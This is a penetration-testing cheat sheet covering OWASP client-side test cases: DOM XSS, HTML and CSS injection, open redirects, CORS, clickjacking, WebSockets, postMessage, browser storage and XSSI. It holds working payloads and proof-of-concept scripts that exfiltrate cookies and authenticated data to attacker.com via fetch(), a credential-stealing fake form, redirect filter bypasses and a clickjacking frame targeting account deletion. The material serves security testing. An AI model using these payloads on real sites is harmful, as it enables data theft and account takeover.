# Client-Side Testing — WSTG-CLNT (01–13)

## CLNT-01: DOM-Based XSS

### Sources (User-Controlled Data)
```javascript
document.URL
document.documentURI
document.referrer
document.baseURI
location.href
location.search
location.hash
location.pathname
window.name
document.cookie
postMessage data
Web Storage (localStorage, sessionStorage)
IndexedDB data
```

### Sinks (Dangerous Functions)
```javascript
// Direct execution
eval()
setTimeout(string)
setInterval(string)
Function(string)
execScript()

// HTML injection
element.innerHTML
element.outerHTML
document.write()
document.writeln()

// URL-based
location.href = ...
location.assign()
location.replace()
window.open()

// Script loading
<script src=...>
```

### Testing
1. Find where user input enters DOM (sources)
2. Trace data flow through JavaScript
3. Check if input reaches a dangerous sink without sanitization
4. Test with: `#<img src=x onerror=alert(1)>` in URL fragment

### Tools
- Browser DevTools (Sources panel, breakpoints)
- DOM Invader (Burp Suite)
- BlueClosure BC Detect

---

## CLNT-02: JavaScript Execution

### Dangerous Patterns to Find
```javascript
eval(userInput)
new Function(userInput)
setTimeout(userInput, 1000)
setInterval(userInput, 1000)
document.write(userInput)
element.innerHTML = userInput
$.html(userInput)   // jQuery
v-html="userInput"  // Vue.js
dangerouslySetInnerHTML  // React
[innerHTML]="userInput"  // Angular
```

---

## CLNT-03: HTML Injection

### Payloads (No Script Execution Needed)
```html
<h1>HACKED</h1>
<form action="http://attacker.com/steal"><input name="user"><input name="pass" type="password"><button>Login</button></form>
<img src="http://attacker.com/logo.png">
<a href="http://attacker.com">Click here for prize</a>
```

---

## CLNT-04: Client-Side URL Redirect (Open Redirect)

### Vulnerable Patterns
```javascript
window.location = userInput
window.location.href = userInput
window.location.replace(userInput)
document.location = userInput
window.open(userInput)
```

### Test Payloads
```
?redirect=http://evil.com
?redirect=//evil.com
?redirect=/\evil.com
?redirect=http://target.com@evil.com
?redirect=http://target.com.evil.com
?next=javascript:alert(1)
?url=data:text/html,<script>alert(1)</script>
```

### Bypass Filters
```
//evil.com
\/\/evil.com
/\evil.com
http://evil.com%00.target.com
http://evil.com?.target.com
http://evil.com#.target.com
http://evil.com\.target.com
```

---

## CLNT-05: CSS Injection

### Payloads
```css
/* Data exfiltration via CSS */
input[value^="a"] { background: url(http://attacker.com/?char=a); }
input[value^="b"] { background: url(http://attacker.com/?char=b); }

/* Expression (old IE) */
xss:expression(alert(1))
```

### Impact
- CSRF token exfiltration via attribute selectors
- Page defacement
- Phishing through visual manipulation

---

## CLNT-06: Client-Side Resource Manipulation

### Test
- Can user control `<script src="...">` attribute?
- Can user control `<link href="...">` attribute?
- Can user control `<iframe src="...">` attribute?
- Can user control dynamically loaded resources?

---

## CLNT-07: CORS Misconfiguration

### Test
```bash
# Test with arbitrary origin
curl -sI https://target.com/api/data -H "Origin: https://evil.com" | grep -i access-control

# Test with null origin
curl -sI https://target.com/api/data -H "Origin: null" | grep -i access-control
```

### Vulnerable Configurations
```
Access-Control-Allow-Origin: *                          ← allows any origin
Access-Control-Allow-Origin: https://evil.com           ← reflects attacker origin
Access-Control-Allow-Origin: null                       ← allows sandboxed iframes
Access-Control-Allow-Credentials: true + wildcard/reflected origin ← critical
```

### Exploitation PoC
```html
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://target.com/api/user/data', true);
xhr.withCredentials = true;
xhr.onload = function() {
  // Send stolen data to attacker
  fetch('https://attacker.com/log?data=' + encodeURIComponent(xhr.responseText));
};
xhr.send();
</script>
```

---

## CLNT-08: Cross-Site Flashing

Legacy concern for Flash-based applications. Test SWF files for:
- `ExternalInterface.call()` with user input
- `loadMovie()` with user-controlled URLs
- `getURL()` with user input

---

## CLNT-09: Clickjacking

### Detection
```bash
curl -sI https://target.com | grep -iE "(x-frame-options|content-security-policy)"
```

### Required Headers
```
X-Frame-Options: DENY
X-Frame-Options: SAMEORIGIN
Content-Security-Policy: frame-ancestors 'none'
Content-Security-Policy: frame-ancestors 'self'
```

### PoC
```html
<style>
  iframe { opacity: 0.01; position: absolute; top: 0; left: 0; width: 100%; height: 100%; }
  button { position: absolute; top: 300px; left: 200px; z-index: -1; }
</style>
<button>Click for free prize!</button>
<iframe src="https://target.com/settings/delete-account"></iframe>
```

---

## CLNT-10: WebSockets

### Test
1. Check if WS connection requires authentication
2. Inject payloads in WS messages (XSS, SQLi)
3. Test CSWSH (Cross-Site WebSocket Hijacking) — like CSRF for WebSockets
4. Check Origin header validation

### CSWSH PoC
```html
<script>
  var ws = new WebSocket("wss://target.com/ws");
  ws.onmessage = function(event) {
    fetch("https://attacker.com/log?data=" + encodeURIComponent(event.data));
  };
</script>
```

---

## CLNT-11: Web Messaging (postMessage)

### Vulnerabilities to Find
```javascript
// Dangerous: no origin check
window.addEventListener("message", function(e) {
  eval(e.data);  // or innerHTML
});

// Dangerous: weak origin check
if (e.origin.indexOf("target.com") !== -1) {
  // bypassed by: evil-target.com or target.com.evil.com
}

// Dangerous: sending to wildcard
otherWindow.postMessage(data, "*");
```

### PoC
```html
<iframe src="https://target.com/page" id="frame"></iframe>
<script>
  document.getElementById("frame").onload = function() {
    this.contentWindow.postMessage('<img src=x onerror=alert(1)>', '*');
  };
</script>
```

---

## CLNT-12: Browser Storage

### Inspect via DevTools Console
```javascript
// Local Storage
for (let i = 0; i < localStorage.length; i++) {
  console.log(localStorage.key(i) + ': ' + localStorage.getItem(localStorage.key(i)));
}

// Session Storage
for (let i = 0; i < sessionStorage.length; i++) {
  console.log(sessionStorage.key(i) + ': ' + sessionStorage.getItem(sessionStorage.key(i)));
}

// IndexedDB
indexedDB.databases().then(dbs => dbs.forEach(db => {
  const req = indexedDB.open(db.name);
  req.onsuccess = () => {
    const d = req.result;
    Array.from(d.objectStoreNames).forEach(store => {
      d.transaction(store).objectStore(store).getAll().onsuccess = e =>
        console.log(store, e.target.result);
    });
  };
}));

// Cookies
console.log(document.cookie);
```

### What to Look For
- Session tokens in localStorage (accessible via XSS)
- API keys, auth tokens in client storage
- PII (email, name, address)
- CryptoKeys with `extractable: true`

---

## CLNT-13: Cross-Site Script Inclusion (XSSI)

### Types
1. **Global variable leakage:** authenticated JS file sets `window.secret = "..."`
2. **Global function parameter leakage:** overwrite function called by authenticated script
3. **CSV theft with quotation:** inject JS in CSV cells
4. **JS runtime errors:** IE9/10 leak data via error messages
5. **Prototype chaining:** override `Array.prototype.forEach` to access `this`

### PoC
```html
<script>
  // Override global function to steal data
  function globalFunction(secretData) {
    fetch('https://attacker.com/steal?data=' + encodeURIComponent(secretData));
  }
</script>
<script src="https://target.com/api/authenticated-data.js"></script>
```

### Mitigation Checks
- Does authenticated JSON/JS use CSRF tokens?
- Does the response use `X-Content-Type-Options: nosniff`?
- Is the response a valid JavaScript assignment or JSONP?
